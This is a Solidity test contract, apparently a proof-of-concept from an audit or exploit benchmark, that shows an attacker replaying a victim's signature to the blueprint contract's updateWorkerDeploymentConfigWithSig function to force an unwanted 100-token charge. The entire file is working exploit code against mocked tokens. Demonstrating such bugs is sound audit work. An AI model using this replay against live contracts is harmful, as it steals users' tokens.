// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L02b2_r3 is ExhibitHarness {
    function exploit() internal override {
        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);
        address attacker = makeAddr("attacker");
        address worker = makeAddr("worker");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // normal owner configuration
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // victim setup: mint and approve for normal protocol use
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        // victim creates agent with token (pays create cost)
        vm.prank(victim);
        blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, dummyAddress, serverURL, address(mockToken), signature
        );
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);

        // worker picks up the deployment request (normal protocol flow)
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        // attacker replays the victim's signature to force an update charge
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, base64Proposal, signature
        );

        assertEq(mockToken.balanceOf(victim), 800e18, "victim not charged update cost");
        _impact("victim_loss", 100e18);
    }
}
